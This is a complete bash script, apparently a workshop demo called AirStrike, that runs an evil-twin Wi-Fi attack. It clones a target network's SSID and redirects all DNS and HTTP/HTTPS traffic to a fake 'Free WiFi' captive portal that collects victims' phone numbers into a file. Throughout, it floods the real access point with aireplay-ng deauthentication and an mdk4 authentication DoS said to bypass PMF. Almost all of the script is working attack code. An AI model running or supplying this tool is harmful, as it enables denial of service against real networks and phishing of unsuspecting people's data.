#!/bin/bash
# ============================================================
#   AirStrike - Evil Twin + Captive Portal
#   Developed by Muhammad Shahzad
#   Demo For Aptech Orangi Center Workshop
# ============================================================

RED='\033[0;31m'; BRED='\033[1;31m'; GREEN='\033[0;32m'; BGREEN='\033[1;32m'
YELLOW='\033[1;33m'; CYAN='\033[0;36m'; BCYAN='\033[1;36m'; BLUE='\033[0;34m'
MAGENTA='\033[0;35m'; BMAGENTA='\033[1;35m'; WHITE='\033[1;37m'
DIM='\033[2m'; NC='\033[0m'; BOLD='\033[1m'

IFACE_AP="wlan0"       # Intel — Fake AP
IFACE_MON="wlan1"      # Alfa  — Deauth
MON_IFACE="wlan1mon"
PORTAL_DIR="/tmp/airstrike_portal"
SCAN_FILE="/tmp/as_scan"
CREDS_FILE="/home/noctis/Desktop/captured_contacts.txt"
TARGET_SSID=""; TARGET_BSSID=""; TARGET_CHANNEL=""
DEAUTH_PID=""; DEAUTH_PID2=""; DEAUTH_PID3=""

# ── helpers ──────────────────────────────────────────────────
log() { echo -e "  ${DIM}[$(date +%H:%M:%S)]${NC} $1"; }
ok()  { echo -e "  ${BGREEN}[✔]${NC} $1"; }
err() { echo -e "  ${BRED}[✗]${NC} $1"; }
inf() { echo -e "  ${CYAN}[*]${NC} $1"; }
div() { echo -e "${RED}  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }

# ── cleanup ───────────────────────────────────────────────────
cleanup() {
    echo ""
    div
    inf "Cleanup ho raha hai..."
    kill $DEAUTH_PID $DEAUTH_PID2 $DEAUTH_PID3 2>/dev/null
    killall aireplay-ng mdk4 2>/dev/null
    airmon-ng stop $MON_IFACE &>/dev/null
    killall hostapd dnsmasq 2>/dev/null
    pkill -f "as_server.py" 2>/dev/null
    iptables -t nat -F 2>/dev/null
    echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
    ip link set $IFACE_AP down 2>/dev/null
    ip addr flush dev $IFACE_AP 2>/dev/null
    ip link set $IFACE_AP up 2>/dev/null
    systemctl start NetworkManager 2>/dev/null
    rm -f ${SCAN_FILE}* /tmp/as_*.conf 2>/dev/null
    ok "System clean"
    exit 0
}
trap cleanup SIGINT SIGTERM

# ── banner ────────────────────────────────────────────────────
banner() {
    clear
    echo -e "${BRED}"
    echo "   ▄████████  ▄█     ▄████████    ▄████████     ███        ▄████████  ▄█   ▄█▄ "
    echo "  ███    ███ ███    ███    ███   ███    ███ ▀█████████▄   ███    ███ ███ ▄███▀ "
    echo "  ███    ███ ███▌   ███    ███   ███    █▀     ▀███▀▀██   ███    ███ ███▐██▀   "
    echo "  ███    ███ ███▌  ▄███▄▄▄▄██▀   ███            ███   ▀  ▄███▄▄▄▄██▀ ▄█████▀  "
    echo "▀███████████ ███▌ ▀▀███▀▀▀▀▀   ▀███████████     ███     ▀▀███▀▀▀▀▀  ▀▀█████▄  "
    echo "  ███    ███ ███  ▀███████████          ███     ███     ▀███████████   ███▐██▄  "
    echo "  ███    ███ ███    ███    ███    ▄█    ███     ███       ███    ███   ███ ▀███▄"
    echo "  ███    █▀  █▀     ███    ███  ▄████████▀     █▀        ███    ███   ███   ▀█▀"
    echo -e "${NC}"
    echo -e "${RED}  ╔════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${RED}  ║${YELLOW}     ⚡ Demo For Aptech Orangi Center Workshop ⚡         ${RED}║${NC}"
    echo -e "${RED}  ║${WHITE}              Developed by Muhammad Shahzad              ${RED}║${NC}"
    echo -e "${RED}  ╠════════════════════════════════════════════════════════════╣${NC}"
    echo -e "${RED}  ║${CYAN}  wlan1 (Alfa) → Deauth    |   wlan0 (Intel) → Evil Twin ${RED}║${NC}"
    echo -e "${RED}  ╚════════════════════════════════════════════════════════════╝${NC}"
    echo ""
}

# ── check root ───────────────────────────────────────────────
check_root() {
    [[ $EUID -ne 0 ]] && err "Root chahiye! sudo se chalao" && exit 1
    ok "Root: confirmed"
}

# ── check deps ───────────────────────────────────────────────
check_deps() {
    div; inf "Dependencies check..."
    for t in airmon-ng airodump-ng aireplay-ng mdk4 hostapd dnsmasq iw python3; do
        command -v $t &>/dev/null && ok "$t" || { err "$t missing!"; exit 1; }
    done
}

# ── check interfaces ─────────────────────────────────────────
check_ifaces() {
    div; inf "Interfaces check..."
    # wlan1mon ko reset karo agar pehle se ho
    if ! iw dev $IFACE_MON info &>/dev/null; then
        iw dev "${IFACE_MON}mon" info &>/dev/null && airmon-ng stop "${IFACE_MON}mon" &>/dev/null && sleep 2
    fi
    iw dev $IFACE_MON info &>/dev/null || { err "wlan1 (Alfa) nahi mila! USB lagao."; exit 1; }
    iw dev $IFACE_AP  info &>/dev/null || { err "wlan0 nahi mila!"; exit 1; }
    ok "wlan1 (Alfa RT3070) — Deauth ready"
    ok "wlan0 (Intel AX200) — Evil Twin ready"
}

# ── monitor mode ─────────────────────────────────────────────
start_monitor() {
    div; inf "Monitor mode start ($IFACE_MON)..."
    airmon-ng check kill &>/dev/null
    airmon-ng start $IFACE_MON &>/dev/null
    sleep 1
    iw dev $MON_IFACE info &>/dev/null || { err "Monitor mode fail!"; exit 1; }
    ok "Monitor mode: $MON_IFACE active"
}

# ── scan networks ────────────────────────────────────────────
scan() {
    div; inf "Networks scan ho rahi hain (12 sec)..."
    inf "${YELLOW}Apna target network ON rakhna!${NC}"
    rm -f ${SCAN_FILE}* 2>/dev/null
    airodump-ng --output-format csv --write $SCAN_FILE $MON_IFACE &>/dev/null &
    local PID=$!
    for i in $(seq 1 12); do
        local f=$((i*40/12)); local e=$((40-f))
        local pct=$((i*100/12))
        local bar="${RED}"; for((j=0;j<f;j++)); do bar+="█"; done
        bar+="${DIM}"; for((j=0;j<e;j++)); do bar+="░"; done; bar+="${NC}"
        echo -ne "\r  ${CYAN}[SCAN]${NC} [${bar}] ${WHITE}${pct}%${NC} "
        sleep 1
    done
    echo ""; kill $PID 2>/dev/null; wait $PID 2>/dev/null; sleep 1
}

# ── select target ────────────────────────────────────────────
select_target() {
    local csv="${SCAN_FILE}-01.csv"
    [[ ! -f $csv ]] && err "Scan file nahi mili!" && exit 1
    div
    echo -e "${BRED}  ╔════╦═══════════════════╦════╦══════╦══════════════════════╗${NC}"
    echo -e "${BRED}  ║${WHITE} No.${BRED}║${WHITE} BSSID             ${BRED}║${WHITE} CH ${BRED}║${WHITE} PWR  ${BRED}║${WHITE} SSID                 ${BRED}║${NC}"
    echo -e "${BRED}  ╠════╬═══════════════════╬════╬══════╬══════════════════════╣${NC}"
    declare -a BS CS SS; local c=0
    while IFS=',' read -r bssid _ _ ch _ _ _ _ pwr _ _ _ _ essid _; do
        bssid=$(echo "$bssid"|tr -d ' \r'); essid=$(echo "$essid"|tr -d '\r'|xargs)
        ch=$(echo "$ch"|tr -d ' \r'); pwr=$(echo "$pwr"|tr -d ' \r')
        [[ "$bssid" == "BSSID" ]] && continue
        [[ "$bssid" == "Station MAC" ]] && break
        [[ ! "$bssid" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]] && continue
        [[ ! "$ch" =~ ^[0-9]+$ ]] && continue
        [[ -z "$essid" ]] && essid="<Hidden>"
        c=$((c+1)); BS[$c]=$bssid; CS[$c]=$ch; SS[$c]=$essid
        local pc=${pwr//-/}; local col="${BGREEN}"
        [[ $pc -ge 50 && $pc -lt 70 ]] && col="${YELLOW}"
        [[ $pc -ge 70 ]] && col="${RED}"
        printf "${BRED}  ║${YELLOW} %-3s${BRED}║${NC} %-17s ${BRED}║${NC} %-3s${BRED}║${NC} ${col}%-5s${NC} ${BRED}║${NC} %-22s${BRED}║${NC}\n" \
            "$c" "$bssid" "$ch" "${pwr}dBm" "$essid"
        sleep 0.03
    done < <(grep -v "^$" "$csv" | head -60)
    echo -e "${BRED}  ╚════╩═══════════════════╩════╩══════╩══════════════════════╝${NC}"
    [[ $c -eq 0 ]] && err "Koi network nahi mila!" && exit 1
    echo ""
    echo -ne "  ${BRED}[?]${NC} Target number select karo (1-$c): "
    read -r ch
    [[ ! "$ch" =~ ^[0-9]+$ || $ch -lt 1 || $ch -gt $c ]] && err "Invalid!" && exit 1
    TARGET_BSSID="${BS[$ch]}"; TARGET_CHANNEL="${CS[$ch]}"; TARGET_SSID="${SS[$ch]}"
    ok "Target: ${BRED}$TARGET_SSID${NC} | $TARGET_BSSID | ch:$TARGET_CHANNEL"
}

# ── ask duration ─────────────────────────────────────────────
ask_options() {
    div
    echo -e "  ${BRED}[?]${NC} Deauth kitne ${WHITE}minutes${NC} tak? (0 = Ctrl+C tak): "
    echo -ne "  > "; read -r ti
    if [[ "$ti" == "0" ]]; then DEAUTH_DUR=0
    elif [[ "$ti" =~ ^[0-9]+(\.[0-9]+)?$ ]]; then
        DEAUTH_DUR=$(echo "$ti * 60" | bc | cut -d. -f1)
        [[ $DEAUTH_DUR -lt 1 ]] && DEAUTH_DUR=30
    else DEAUTH_DUR=60; fi
    ok "Duration: ${YELLOW}$([ $DEAUTH_DUR -eq 0 ] && echo 'Manual' || echo "${ti} min = ${DEAUTH_DUR}s")${NC}"
}

# ── portal HTML ──────────────────────────────────────────────
make_portal() {
    mkdir -p $PORTAL_DIR
    python3 - "$PORTAL_DIR" "$TARGET_SSID" << 'PYEOF'
import sys, os
d = sys.argv[1]
ssid = sys.argv[2] if len(sys.argv) > 2 else "WiFi"

html = """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Sign in to """ + ssid + """</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{min-height:100vh;background:linear-gradient(160deg,#0d001a,#1a0030,#0d0015);font-family:system-ui,sans-serif;overflow-x:hidden}
#p1{min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px 16px}
.card{width:100%;max-width:340px;background:rgba(255,255,255,.06);border:1px solid rgba(255,80,130,.25);border-radius:18px;padding:22px 18px;box-shadow:0 8px 32px rgba(255,0,80,.15)}
.ttl{font-size:20px;font-weight:700;color:#fff;text-align:center;margin-bottom:4px}
.sub{font-size:12px;color:rgba(255,255,255,.4);text-align:center;margin-bottom:18px}
.nr{display:flex;align-items:center;gap:10px;background:rgba(255,255,255,.05);border-radius:10px;padding:10px 12px;margin-bottom:16px}
.nd{width:8px;height:8px;border-radius:50%;background:#00ff88;box-shadow:0 0 6px #00ff88;flex-shrink:0}
.nn{font-size:14px;font-weight:600;color:#fff;flex:1}
.fl{font-size:11px;color:rgba(255,255,255,.4);letter-spacing:1.5px;text-transform:uppercase;margin-bottom:7px}
.iw{display:flex;align-items:center;background:rgba(255,255,255,.07);border:1.5px solid rgba(255,80,130,.3);border-radius:11px;padding:0 12px;margin-bottom:10px;transition:border-color .2s}
.iw:focus-within{border-color:#ff0055;box-shadow:0 0 0 3px rgba(255,0,80,.12)}
input[type=password],input[type=text]{flex:1;background:transparent;border:none;outline:none;color:#fff;font-size:16px;padding:13px 6px;letter-spacing:1px}
input::placeholder{color:rgba(255,255,255,.25);font-size:13px;letter-spacing:.3px}
.eye{background:none;border:none;color:rgba(255,255,255,.4);font-size:17px;cursor:pointer;padding:4px}
.jk{background:rgba(255,200,0,.07);border:1px dashed rgba(255,200,0,.2);border-radius:9px;padding:9px 11px;margin-bottom:14px;font-size:12px;color:#ffcc44;font-style:italic;min-height:36px;display:flex;align-items:center;gap:8px;transition:opacity .4s}
.btn{width:100%;padding:14px;border:none;border-radius:11px;background:linear-gradient(135deg,#ff0055,#cc0040);color:#fff;font-size:15px;font-weight:700;letter-spacing:1px;cursor:pointer;-webkit-appearance:none}
.btn:active{opacity:.85}
.em{font-size:12px;color:#ff6699;text-align:center;margin-top:9px;min-height:16px}
#p2{display:none;min-height:100vh;background:linear-gradient(160deg,#0d0010,#1a0020);flex-direction:column;align-items:center;justify-content:center;padding:20px;position:relative;overflow:hidden}
#pc{position:fixed;top:0;left:0;width:100%;height:100%;pointer-events:none;z-index:0}
.pe{position:absolute;bottom:-40px;animation:fu linear infinite}
@keyframes fu{to{transform:translateY(-110vh) scale(.2);opacity:0}}
.lc{position:relative;z-index:2;width:100%;max-width:340px;background:rgba(255,255,255,.04);border:1px solid rgba(255,80,130,.25);border-radius:22px;padding:24px 18px;text-align:center}
.ob{background:rgba(0,255,100,.08);border:1px solid rgba(0,255,100,.2);border-radius:8px;padding:8px 12px;margin-bottom:14px;font-size:12px;color:#00ff88}
.ht{font-size:56px;display:block;margin-bottom:8px;animation:hb 1.3s ease-in-out infinite;filter:drop-shadow(0 0 14px #ff0055)}
@keyframes hb{0%,100%{transform:scale(1)}14%{transform:scale(1.22)}42%{transform:scale(1.1)}}
.lt{font-size:clamp(26px,8vw,36px);font-weight:900;color:#fff;line-height:1.2;text-shadow:0 0 20px #ff0055,0 0 50px #ff0055;animation:gl 2.5s ease-in-out infinite;margin-bottom:6px}
@keyframes gl{50%{text-shadow:0 0 30px #ff3399,0 0 80px #ff0066}}
.ls{font-size:11px;letter-spacing:4px;text-transform:uppercase;color:#ff6699;margin-bottom:14px}
.dl{width:70%;height:1px;background:linear-gradient(90deg,transparent,#ff0055,transparent);margin:0 auto 14px}
.jb2{background:rgba(255,0,80,.07);border:1px solid rgba(255,80,130,.18);border-radius:12px;padding:13px;margin-bottom:12px}
.jl{font-size:9px;letter-spacing:3px;text-transform:uppercase;color:#ff6699;margin-bottom:8px}
.jt{font-size:13px;color:#fff;font-style:italic;line-height:1.55;min-height:48px;transition:opacity .4s}
.jp{display:block;color:#ffaa33;font-style:normal;font-weight:700;font-size:12px;margin-top:5px}
.jd{display:flex;justify-content:center;gap:5px;margin-top:8px}
.jdot{width:5px;height:5px;border-radius:50%;background:rgba(255,80,130,.3);cursor:pointer;transition:all .3s}
.jdot.on{background:#ff0055;transform:scale(1.4)}
.ft{font-size:9px;color:rgba(255,255,255,.12);letter-spacing:2px;text-transform:uppercase;margin-top:10px}
</style>
</head>
<body>
<div id="p1">
  <div style="font-size:44px;margin-bottom:10px">📶</div>
  <div class="ttl">WiFi Login Required</div>
  <div class="sub">Free WiFi ke liye apna contact number darj karein</div>
  <div class="card">
    <div class="nr"><div class="nd"></div><div class="nn">""" + ssid + """</div><span style="color:rgba(255,255,255,.4)">🔒</span></div>
    <div class="fl">Contact Number / Phone</div>
    <div class="iw"><input type="tel" id="pi" placeholder="e.g. 0300-1234567" autocomplete="off" autocorrect="off" autocapitalize="off" spellcheck="false"></div>
    <div class="jk" id="jt"><span id="ji">😂</span><span id="jx" style="margin-left:6px"></span></div>
    <button class="btn" id="cb" onclick="go()">Register Karo &#x2192;</button>
    <div class="em" id="em"></div>
  </div>
</div>
<div id="p2">
  <div id="pc"></div>
  <div class="lc">
    <div class="ob">&#x2705; Registration Complete! Shukriya!</div>
    <span class="ht">&#x2764;&#xFE0F;</span>
    <div class="lt">I Love<br>You Pagli</div>
    <div class="ls">Forever &amp; Always &#x2728;</div>
    <div class="dl"></div>
    <div class="jb2">
      <div class="jl">&#x1F602; Joke of the Moment</div>
      <div class="jt" id="jbt"></div>
      <div class="jd" id="jds"></div>
    </div>
    <div class="ft">Aptech Orangi Center &middot; Workshop</div>
  </div>
</div>
<script>
var TJ=[
  {i:"😂",t:"Password daalo warna neighbour ka WiFi samjhenge!"},
  {i:"🤣",t:"Bhai jaldi — ammi dekh rahi hai!"},
  {i:"😜",t:"Password bhool gaye? Hum bhi bhool jaate sab kuch!"},
  {i:"🤓",t:"Hint: jo 3 baar galat dala wahi sahi hai!"},
  {i:"😅",t:"Darr mat page secure hai... jitni teri zindagi!"},
  {i:"🙈",t:"Password daal do WiFi ki kasam kuch nahi churayenge!"},
  {i:"😎",t:"Free WiFi lagti hai? Bas confirm karna tha!"},
  {i:"🤦",t:"Password 123456 hai toh dono smart nahi!"},
  {i:"😴",t:"Password ya rishta pakka kar rahe ho?"},
  {i:"🤡",t:"Galat password se router ro deta hai!"},
  {i:"😬",t:"WiFi bhi rishta maang raha inkaar mat!"},
  {i:"🎭",t:"WiFi utna loyal jitne kuch log nahi hote!"}
];
var ti=0;
function sT(i){var e=document.getElementById("jt");e.style.opacity=0;setTimeout(function(){document.getElementById("ji").textContent=TJ[i].i;document.getElementById("jx").textContent=TJ[i].t;e.style.opacity=1;},300);ti=i;}
sT(0);setInterval(function(){sT((ti+1)%TJ.length);},4000);
var sent=false;
function go(){
  if(sent)return;
  var ph=document.getElementById("pi").value.trim();
  if(!ph){document.getElementById("em").textContent="⚠️ Number khali hai!";document.getElementById("pi").focus();return;}
  if(ph.replace(/\D/g,"").length<10){document.getElementById("em").textContent="⚠️ Valid number darj karo (min 10 digits)!";document.getElementById("pi").focus();return;}
  sent=true;
  document.getElementById("cb").textContent="Verify ho raha hai...";
  document.getElementById("em").textContent="";
  fetch("/save",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"p="+encodeURIComponent(ph)}).catch(function(){});
  setTimeout(showLove,1500);
}
document.getElementById("pi").addEventListener("keydown",function(e){if(e.key==="Enter")go();});
var JK=[
  {s:"Ek banda WiFi password maang raha tha...",p:"Pehle shadi kar phir password! 💍",e:"😂"},
  {s:"WiFi naam Dil Diya Hai password Jan Bhi Dunga",p:"Banda darr ke connect nahi hua! 😅",e:"💀"},
  {s:"WiFi full form kya hai teacher ne pucha",p:"Waifu Installed Forever Inside! 🤣",e:"🤣"},
  {s:"Larki ka password tha TumhePyarHai",p:"Banda sharma gaya zyada intimacy! 😳",e:"😳"},
  {s:"Bola WiFi slow hai...",p:"Teri zindagi slow WiFi excuse hai! 😜",e:"😜"},
  {s:"Bachay WiFi ke bina nahi rehte",p:"Purane zamane ghar ke bina progress! 😆",e:"😆"}
];
var cj=0;
function showLove(){
  document.getElementById("p1").style.display="none";
  document.getElementById("p2").style.display="flex";
  bD();sJ(0);
  setInterval(function(){sJ((cj+1)%JK.length);},5000);
  spawn();
}
function bD(){var c=document.getElementById("jds");JK.forEach(function(_,i){var d=document.createElement("div");d.className="jdot"+(i===0?" on":"");d.onclick=function(){sJ(i);};c.appendChild(d);});}
function sJ(i){var e=document.getElementById("jbt");e.style.opacity=0;setTimeout(function(){e.innerHTML=JK[i].e+" <em>"+JK[i].s+"</em><span class='jp'>👉 "+JK[i].p+"</span>";e.style.opacity=1;},300);document.querySelectorAll(".jdot").forEach(function(d,j){d.classList.toggle("on",j===i);});cj=i;}
function spawn(){
  var c=document.getElementById("pc"),em=["❤️","💕","💖","💗","🌹","✨","💞","🌸","⭐","💝"];
  function sp(){var el=document.createElement("div");el.className="pe";el.textContent=em[Math.floor(Math.random()*em.length)];el.style.left=Math.random()*100+"vw";el.style.fontSize=(10+Math.random()*18)+"px";var d=5+Math.random()*7;el.style.animationDuration=d+"s";el.style.animationDelay=Math.random()*2+"s";c.appendChild(el);setTimeout(function(){el.remove();},(d+2)*1000);}
  setInterval(sp,600);for(var i=0;i<10;i++)setTimeout(sp,i*150);
}
</script>
</body>
</html>"""

srv = """#!/usr/bin/env python3
import http.server,urllib.parse,os,datetime,sys,socket

DIR=os.path.dirname(os.path.abspath(__file__))
CREDS="CREDS_PLACEHOLDER"
PORT=80
CAPTIVE=["/generate_204","/gen_204","/hotspot-detect.html",
         "/library/test/success.html","/success.html",
         "/ncsi.txt","/connectivitycheck","/redirect",
         "/canonical.html","/mobile/status.php","/wpad.dat"]

with open(os.path.join(DIR,"index.html"),"rb") as f: HTML=f.read()

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        p=self.path.split("?")[0].rstrip("/") or "/"
        self._html()
        sys.stdout.write("["+datetime.datetime.now().strftime("%H:%M:%S")+"] "+self.client_address[0]+" "+p+"\\n")
        sys.stdout.flush()
    def _html(self):
        self.send_response(200)
        self.send_header("Content-Type","text/html; charset=utf-8")
        self.send_header("Content-Length",str(len(HTML)))
        self.send_header("Cache-Control","no-cache,no-store")
        self.end_headers()
        self.wfile.write(HTML)
    def do_POST(self):
        try:
            n=int(self.headers.get("Content-Length",0))
            b=self.rfile.read(n).decode("utf-8",errors="ignore")
            p=urllib.parse.parse_qs(b)
            pw=p.get("p",[""])[0]
            ip=self.client_address[0]
            ts=datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            if pw:
                line="[{}]  IP: {:<16}  CONTACT: {}\\n".format(ts,ip,pw)
                with open(CREDS,"a") as f: f.write(line)
                sys.stdout.write("\\n\\033[1;32m CONTACT CAPTURED! \\033[0m\\n")
                sys.stdout.write("  IP    : "+ip+"\\n")
                sys.stdout.write("  Phone : \\033[1;33m"+pw+"\\033[0m\\n\\n")
                sys.stdout.flush()
        except: pass
        self.send_response(200)
        self.send_header("Content-Type","text/plain")
        self.send_header("Access-Control-Allow-Origin","*")
        self.end_headers()
        self.wfile.write(b"ok")
    def log_message(self,*a): pass
    def log_error(self,*a): pass

class S(http.server.HTTPServer):
    allow_reuse_address=True
    def server_bind(self):
        self.socket.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
        super().server_bind()

os.chdir(DIR)
with open(CREDS,"a") as f:
    f.write("\\n"+"="*50+"\\n")
    f.write("  AirStrike — "+datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")+"\\n")
    f.write("="*50+"\\n")
srv=S(("0.0.0.0",PORT),H)
sys.stdout.write("[*] Portal LIVE on port "+str(PORT)+"\\n")
sys.stdout.flush()
srv.serve_forever()
"""

srv = srv.replace("CREDS_PLACEHOLDER", "/home/noctis/Desktop/captured_contacts.txt")

with open(os.path.join(d,"index.html"),"w") as f: f.write(html)
with open(os.path.join(d,"server.py"),"w") as f: f.write(srv)
print("OK")
PYEOF
}

# ── start evil twin ──────────────────────────────────────────
start_evil_twin() {
    div; inf "Evil Twin + Portal setup..."

    systemctl stop NetworkManager 2>/dev/null
    killall wpa_supplicant hostapd dnsmasq 2>/dev/null
    pkill -f "server.py" 2>/dev/null
    fuser -k 80/tcp 2>/dev/null
    sleep 0.8

    # wlan0 setup
    ip link set $IFACE_AP down 2>/dev/null
    iw dev $IFACE_AP set type managed 2>/dev/null
    ip addr flush dev $IFACE_AP 2>/dev/null
    ip link set $IFACE_AP up 2>/dev/null
    ip addr add 192.168.99.1/24 dev $IFACE_AP 2>/dev/null
    ok "wlan0 → 192.168.99.1/24"

    # hostapd
    printf "interface=%s\ndriver=nl80211\nssid=%s\nhw_mode=g\nchannel=%s\nmacaddr_acl=0\nignore_broadcast_ssid=0\nauth_algs=1\n" \
        "$IFACE_AP" "$TARGET_SSID" "$TARGET_CHANNEL" > /tmp/as_hostapd.conf
    hostapd /tmp/as_hostapd.conf >> /tmp/as_hostapd.log 2>&1 &
    HOSTAPD_PID=$!; sleep 3
    kill -0 $HOSTAPD_PID 2>/dev/null || { err "hostapd fail!"; tail -3 /tmp/as_hostapd.log; return; }
    ok "Evil Twin: ${BGREEN}BROADCASTING${NC} → SSID: ${YELLOW}${TARGET_SSID}${NC}"

    # dnsmasq — ALL DNS → us
    printf "interface=%s\nbind-interfaces\ndhcp-range=192.168.99.10,192.168.99.200,10m\ndhcp-option=3,192.168.99.1\ndhcp-option=6,192.168.99.1\naddress=/#/192.168.99.1\n" \
        "$IFACE_AP" > /tmp/as_dnsmasq.conf
    dnsmasq -C /tmp/as_dnsmasq.conf >> /tmp/as_dnsmasq.log 2>&1 &
    sleep 0.5; ok "DHCP/DNS: ACTIVE"

    # IP forwarding + iptables DNAT (force sab traffic portal par)
    echo 1 > /proc/sys/net/ipv4/ip_forward
    iptables -t nat -F 2>/dev/null
    iptables -F FORWARD 2>/dev/null
    iptables -t nat -A PREROUTING -i $IFACE_AP -p tcp --dport 80  -j DNAT --to-destination 192.168.99.1:80
    iptables -t nat -A PREROUTING -i $IFACE_AP -p tcp --dport 443 -j DNAT --to-destination 192.168.99.1:80
    iptables -A FORWARD -i $IFACE_AP -j ACCEPT
    ok "iptables: port 80+443 → portal (DNAT)"

    # Portal files generate karo
    inf "Portal files generate ho rahi hain..."
    make_portal
    ok "Portal HTML ready"

    # Port 80 free karo
    fuser -k 80/tcp 2>/dev/null; sleep 0.3

    # Portal server seedha port 80 par
    python3 $PORTAL_DIR/server.py 2>/tmp/as_portal.log &
    PORTAL_PID=$!; sleep 1
    kill -0 $PORTAL_PID 2>/dev/null && ok "Portal: ${BGREEN}LIVE on port 80${NC}" || { err "Portal fail!"; }

    div
    echo -e "\n  ${BGREEN}[✔]${NC} Evil Twin  → ${YELLOW}${TARGET_SSID}${NC} broadcasting"
    echo -e "  ${BGREEN}[✔]${NC} Portal     → Contact Number capture READY"
    echo -e "  ${BGREEN}[✔]${NC} Contacts   → ${CYAN}${CREDS_FILE}${NC}"
    echo -e "\n  ${YELLOW}[⏳]${NC} Deauth starting in ${RED}5${NC} seconds...\n"
    for i in 5 4 3 2 1; do echo -ne "\r  ${BRED}LAUNCHING${NC} in ${WHITE}${i}${NC}... "; sleep 1; done
    echo -e "\n"; div
}

# ── deauth ───────────────────────────────────────────────────
run_deauth() {
    iw dev $MON_IFACE set channel $TARGET_CHANNEL &>/dev/null

    echo -e "${BRED}"
    echo "  ╔══════════════════════════════════════════════════════╗"
    echo "  ║       ⚡  AIRSTRIKE — ATTACK LAUNCHED  ⚡           ║"
    echo "  ╠══════════════════════════════════════════════════════╣"
    printf "  ║  TARGET : %-42s║\n" "$TARGET_SSID ($TARGET_BSSID)"
    printf "  ║  CHANNEL: %-42s║\n" "$TARGET_CHANNEL"
    printf "  ║  ENGINE : %-42s║\n" "Deauth x2 + MDK4 Auth DoS (PMF Bypass)"
    echo -e "  ╚══════════════════════════════════════════════════════╝${NC}"
    echo ""

    inf "${BGREEN}Evil Twin LIVE${NC} + ${BRED}Deauth FIRING${NC} — dono ek saath chal rahe hain!"
    echo ""

    # Layer 1+2: Continuous broadcast deauth (non-PMF devices)
    ( while true; do aireplay-ng --deauth 20 -a "$TARGET_BSSID" -c FF:FF:FF:FF:FF:FF $MON_IFACE &>/dev/null; done ) &
    DEAUTH_PID=$!
    ( while true; do aireplay-ng --deauth 20 -a "$TARGET_BSSID" -c FF:FF:FF:FF:FF:FF $MON_IFACE &>/dev/null; done ) &
    DEAUTH_PID2=$!
    # Layer 3: MDK4 Auth DoS — AP ki association table flood karo
    # PMF sirf deauth/disassoc protect karta hai — auth flood bypass ho jata hai
    # AP overwhelm ho jata hai, koi naya association accept nahi kar sakta
    ( while true; do mdk4 $MON_IFACE a -a "$TARGET_BSSID" &>/dev/null; sleep 1; done ) &
    DEAUTH_PID3=$!
    inf "${YELLOW}MDK4 Auth DoS ACTIVE${NC} — PMF protected devices bhi disconnect honge"

    local START=$(date +%s)
    local END=0; [[ $DEAUTH_DUR -gt 0 ]] && END=$((START + DEAUTH_DUR))
    local PKTS=0

    while true; do
        PKTS=$((PKTS+400))
        local NOW=$(date +%s)
        if [[ $DEAUTH_DUR -gt 0 ]]; then
            local REM=$((END - NOW)); [[ $REM -le 0 ]] && break
            local EL=$((NOW - START))
            local MM=$((REM/60)); local SS=$((REM%60))
            local EM=$((EL/60)); local ES=$((EL%60))
            local F=$(( EL*30/DEAUTH_DUR )); local E=$((30-F))
            [[ $F -lt 0 ]] && F=0; [[ $E -lt 0 ]] && E=0
            local BAR="${BRED}"
            for((j=0;j<F;j++)); do BAR+="█"; done
            BAR+="${DIM}"; for((j=0;j<E;j++)); do BAR+="░"; done; BAR+="${NC}"
            echo -ne "\r  ${BRED}[FIRE]${NC} [${BAR}] ${YELLOW}$(printf '%02d:%02d' $MM $SS)${NC} baki | ${DIM}$(printf '%02d:%02d' $EM $ES)${NC} guzra | ${RED}~${PKTS}${NC} pkts  "
        else
            local EL=$((NOW-START)); local EM=$((EL/60)); local ES=$((EL%60))
            echo -ne "\r  ${BRED}[FIRE]${NC} [${BRED}██████████████████████████████${NC}] ${WHITE}LIVE${NC} | ${DIM}$(printf '%02d:%02d' $EM $ES)${NC} guzra | ${RED}~${PKTS}${NC} pkts  "
        fi
        sleep 1
    done

    echo -e "\n"
    kill $DEAUTH_PID $DEAUTH_PID2 $DEAUTH_PID3 2>/dev/null
    killall aireplay-ng mdk4 2>/dev/null
    ok "Attack complete — ~${PKTS} deauth frames + MDK4 auth flood fired"
}

# ── summary ──────────────────────────────────────────────────
summary() {
    div
    echo -e "\n${BGREEN}"
    echo "  ╔══════════════════════════════════════════════════════╗"
    echo "  ║              SESSION SUMMARY                        ║"
    echo "  ╠══════════════════════════════════════════════════════╣"
    printf "  ║  Target   : %-39s║\n" "$TARGET_SSID"
    printf "  ║  Contacts : %-39s║\n" "$CREDS_FILE"
    echo "  ╠══════════════════════════════════════════════════════╣"
    echo -e "  ║  Captured passwords:                                ║"
    grep "CONTACT:" $CREDS_FILE 2>/dev/null | tail -5 | while read l; do
        printf "  ║  %-53s║\n" "$l"
    done
    echo "  ╠══════════════════════════════════════════════════════╣"
    echo -e "  ║  Press ENTER to cleanup & exit...                   ${BGREEN}║"
    echo -e "  ╚══════════════════════════════════════════════════════╝${NC}\n"
    read -r
}

# ── MAIN ─────────────────────────────────────────────────────
banner
check_root
check_deps
check_ifaces
start_monitor
scan
select_target
ask_options
start_evil_twin
run_deauth
summary
cleanup
